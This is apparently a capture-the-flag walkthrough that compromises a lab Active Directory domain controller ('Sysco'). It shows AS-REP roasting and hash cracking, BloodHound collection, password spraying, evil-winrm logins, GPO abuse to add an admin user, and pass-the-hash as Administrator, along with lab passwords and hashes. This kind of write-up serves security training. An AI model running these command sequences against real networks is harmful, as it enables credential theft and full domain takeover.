---
title: Sysco Walkthrough - Hacksmarter
date: 2026-12-08 00:00:00 +0000
categories: [Active Directory]
tags: [Windows, Privilege Escalation, DLL hijacking, Bloodhound]
media_subpath: /assets/img/sysco-walkthrough/
render_with_liquid: false
---

## Scope

| IP | Domain |
| --- | --- |
| 10.1.116.103 |  |

---

## Credentials (If Provided)

| username | n/a |
| --- | --- |
| password | n/a |

---

## Machine Specific Summary

- [ ]  Nmap the Target via rustscan
- [ ]  Enumerate HTTP
    - [ ]  Prepare wordlist from mentioned users in web application.
    - [ ]  Kerbrute all the users to find valid users. Found 3 valid Users
- [ ]  ASRep Roasting
    - [ ]  Found Jack.Dowland User
    - [ ]  Cracked the hash.
        - [ ]  Exfiltrated data from bloodhound-python.
- [ ]  HTTP
    - [ ]  Enumerated the Web Application to find Roundcube login panel
        - [ ]  Used jack’s credentials.
    - [ ]  Roundcube
        - [ ]  In the Roundcube dashboard → sent mail → Found hashed password for lainey.
            - [ ]  Cracked the hashed password using john
- [ ]  Initial Access
    - [ ]  After enumerating the Bloodhound focused for lainey, we got to know that this user is in Remote Management Group so clearly we can login as winrm.
    - [ ]  Login as Lainey.moore using evil-winrm.
        - [ ]  Found user.txt
        - [ ]  Inside there was a rabbit hole named xampp and mysql we dumped the data but didn’t found anything.
        - [ ]  Enumerated the directory to find putty .lnk file that exposes the password, whose password we don’t know.
- [ ]  Logged in as Greg
    - [ ]  Used password spraying to find greg user.
    - [ ]  Shell as Greg in winrm.
    - [ ]  Bloodhound exposed greg has GPO genericWrite access.
        - [ ]  Used pygpoabuse python script that created a new user with admin access named john.
        - [ ]  Provided greg full admin access over DC.
    - [ ]  Impacket-secret dump to find admin NTLM hash.
- [ ]  Logged in as Administrator
    - [ ]  Used NTLM hash and logged in as Administrator
    - [ ]  Found root.txt

---

# Starting of Walkthrough

## Enumeration

### Nmap Output

```bash
# Nmap 7.99 scan initiated Thu Dec  3 14:01:30 2026 as: /usr/lib/nmap/nmap -vvv -p 53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5357,5985,9389,49664,49673,49674,49677,49732,49734 -sV -v -A -Pn -oN nmap.txt 10.1.116.103
Nmap scan report for 10.1.116.103
Host is up, received user-set (0.20s latency).
Scanned at 2026-12-03 14:01:31 UTC for 118s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 126 Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.2.12)
|_http-title: Index - Sysco MSP
| http-methods: 
|   Supported Methods: POST OPTIONS HEAD GET TRACE
|_  Potentially risky methods: TRACE
|_http-server-header: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
|_http-favicon: Unknown favicon MD5: DD229045B1B32B2F2407609235A23238
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-03 14:01:37Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: SYSCO.LOCAL, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: SYSCO.LOCAL, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-12-03T14:03:19+00:00; -1s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: SYSCO
|   NetBIOS_Domain_Name: SYSCO
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: SYSCO.LOCAL
|   DNS_Computer_Name: DC01.SYSCO.LOCAL
|   DNS_Tree_Name: SYSCO.LOCAL
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-03T14:02:43+00:00
| ssl-cert: Subject: commonName=DC01.SYSCO.LOCAL
| Issuer: commonName=DC01.SYSCO.LOCAL
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-02T13:57:11
| Not valid after:  2027-06-03T13:57:11
| MD5:     ebeb cbd5 1d65 12f6 b4b2 4dcf 22d6 b227
| SHA-1:   fb89 afb8 8c9d 552c 0977 a2f1 bf4f fc79 a34e 4cee
| SHA-256: 5d52 d711 777f 26cf 5ffd ea5f 0a43 4203 d8a5 c192 673b 2568 2c99 1396 7b9e 15fd
| -----BEGIN CERTIFICATE-----
| MIIC5DCCAcygAwIBAgIQdB2F7m1F9bxEyDqlAGks+jANBgkqhkiG9w0BAQsFADAb
| MRkwFwYDVQQDExBEQzAxLlNZU0NPLkxPQ0FMMB4XDTI2MTIwMjEzNTcxMVoXDTI3
| MDYwMzEzNTcxMVowGzEZMBcGA1UEAxMQREMwMS5TWVNDTy5MT0NBTDCCASIwDQYJ
| KoZIhvcNAQEBBQADggEPADCCAQoCggEBALPTl98+Aklury8BbmwvRzM32v+qjjH3
| ZrNdl+A2TwfhAw4mpYNw1l0SJglhcUcVH/5ZJkOiZxxL65kYPYPpt+hUmQcauKwD
| I2BKOrLXu3k2xlQUUFs1rozMhTlpnoynF7zDDiRfh1KzsrZKVzjnNtTcEfGTEuD2
| Qbh7qhkRJJQYcjkNn/+wXPhjKp7uwJNyQqICQyR6GPmhd8BJIqPTuhX4/A9dtIwy
| DQiX68d5r7eGOsyrIRZziokCfbsT/6czr/WdYCNBbMCBtuCIFiY0N9h0QZnMXUGL
| oT5NC8VFrzLJNINxMQs2yiPPpMNdKgTEHnxPw4tby7pWQU0d6obIWPECAwEAAaMk
| MCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqGSIb3DQEB
| CwUAA4IBAQBlDZwz8siuwmeyTtw1QqXA02Gcnc0oGG6O50rq+MTNX1D6MTyYd9sP
| 00b53XnS2LKuCXvt57Z+JE4zm70gpCFp/x1CPtBK9CgxEG6IzsqOboz1+HL/Qn6D
| JMgiJcO1bQmyq3e2biLakSgDBCRgnWsRvFVs+SWnS7IIW6SCrzyhIK2miUpsGh1S
| z1woNIqOEno+jP173/elUjOCH0T+soWERgNULVePxrWOG6nKbsFJRapgatm4zCBG
| yKpry2zu/u77b0Yya29SLNzv4PCLPsDFGF4xKSBa3V00JNbNdsud5KkYc/6KgbZg
| CM4ytjto9m5mrEhLeilC4C71sEW/cjhv
|_-----END CERTIFICATE-----
5357/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Service Unavailable
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49673/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49674/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49677/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49732/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49734/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=12/3%OT=53%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B1176B1%P=x86_64-pc-linux-gnu)
SEQ(SP=105%GCD=1%ISR=10D%TI=I%TS=A)
SEQ(SP=108%GCD=1%ISR=10E%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.005 days (since Thu Dec  3 13:56:28 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=264 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-03T14:02:44
|_  start_date: N/A
|_clock-skew: mean: 0s, deviation: 1s, median: 0s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 4215/tcp): CLEAN (Timeout)
|   Check 2 (port 22857/tcp): CLEAN (Timeout)
|   Check 3 (port 11355/udp): CLEAN (Timeout)
|   Check 4 (port 51616/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   194.27 ms 10.200.0.1
2   ...
3   195.90 ms 10.1.116.103

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Dec  3 14:03:29 2026 -- 1 IP address (1 host up) scanned in 119.57 seconds
```

### SMB Enumeration

#### Generate Hosts file

![alt text](image.png)

![alt text](image-1.png)

Didn’t find anything

![alt text](image-2.png)

### HTTP Enumeration

Homepage

![alt text](image-3.png)

Let’s find user and any other information we can use of.

![alt text](image-4.png)

Now we generate wordlist from this info.

![alt text](image-5.png)

Let’s use Kerbrute to find valid users. Found 3 Users.

![alt text](image-6.png)

![alt text](image-7.png)

## Let’s Try AS-Rep Roasting

And here after running we got the password for Jack Dowland.

![alt text](image-8.png)

### Let’s crack it via John

Save this hash in hash.txt.

```bash
echo '$krb5asrep$23$Jack.Dowland@SYSCO.LOCAL:ed8b30b4fd176e422447629b42c065c2$68b7f7e5e736565dcfacb72093a17c893c9ee6adb9fda4b00001c67b4693ad8772673188085e236089e630f16aa0668b9e1b33d4d309885f00ed637f9693c717c1e0ef4fb3eccfa3880e36a3248ecabc3fe63ac55d315a238b7b99d76d2276b16d261d359b95678007e799aaff58e1487fe138500810ab7221c97308c34bd5c18605d59b83e22276b6c87863398d366e53deeb0d413d6c1ff903ece153add5458c2062519a3ec67a9b1c84ce2b5b78ac59998a4eff8f5c9d54ffa07c58d8344fb32e5b09a82390729ea9e1f9fede8fff99049cb743e3b6a5d3cf842f1ed6e782e4ad9e9c871e5a78d064' > hash.txt
```

![alt text](image-9.png)

After running this we got Jack Dowland password. 

```bash
john hash.txt -w=/usr/share/wordlists/rockyou.txt
```

![alt text](image-10.png)

## Checking the access of the user and pass on multiple services enabled.

```bash
Smb - Confirmed
RDP - Confirmed (No Gui)
Winrm - Invalid
```

![alt text](image-11.png)

## Bloodhound Exfilteration

```bash
bloodhound-python -u 'Jack.Dowland' -p 'musicman1' -d 'sysco.local' -ns 10.1.116.103 -c ALL --zip --dns-tcp
```

![alt text](image-12.png)

Feroxbuster output gives us Roundcube.

![alt text](image-13.png)

![alt text](image-14.png)

![alt text](image-15.png)

Logged in as Jack

![alt text](image-16.png)

![alt text](image-17.png)

![alt text](image-18.png)

### Cracking the hash

```bash
cat hash1.txt
john hash1.txt -w=/usr/share/wordlists/rockyou.txt
```

![alt text](image-19.png)

![alt text](image-20.png)

```bash
nxc smb 10.1.116.103 -u users.txt -p "Chocolate1"
```

![alt text](image-21.png)

Key Finding Lainey is in the Remote Managements Groups, meaning we can access winrm using lainey credentials.

![alt text](image-22.png)

## Shell as lainey

```bash
nxc winrm 10.1.116.103 -u lainey.moore -p "Chocolate1"
```

![alt text](image-23.png)

```bash
evil-winrm -i 10.1.116.103 -u lainey.moore -p "Chocolate1"
```

![alt text](image-24.png)

![alt text](image-25.png)

# Privilege Escalation to Administrator

![alt text](image-26.png)

![alt text](image-27.png)

```bash
nxc winrm 10.1.116.103 -u users.txt -p '5y5coSmarter2025!!!'
```

![alt text](image-28.png)

```bash
evil-winrm -i 10.1.116.103 -u greg.shields -p '5y5coSmarter2025!!!'
```

![alt text](image-29.png)

Now we can see the GPO exploitation path clearly

![alt text](image-30.png)

We will use pyGPOAbuse.

![alt text](image-31.png)

![alt text](image-32.png)

john:H4x00r123

After waiting for some time, we got the user reflected in the domain, lets try to login

![alt text](image-33.png)

![alt text](image-34.png)

![alt text](image-35.png)

```bash
nxc smb 10.1.116.103 -u Administrator -H '50cebf01ad04b46ba1b26d867537f56f'
evil-winrm -i 10.1.116.103 -u Administrator -H '50cebf01ad04b46ba1b26d867537f56f'
```

![alt text](image-36.png)

![alt text](image-37.png)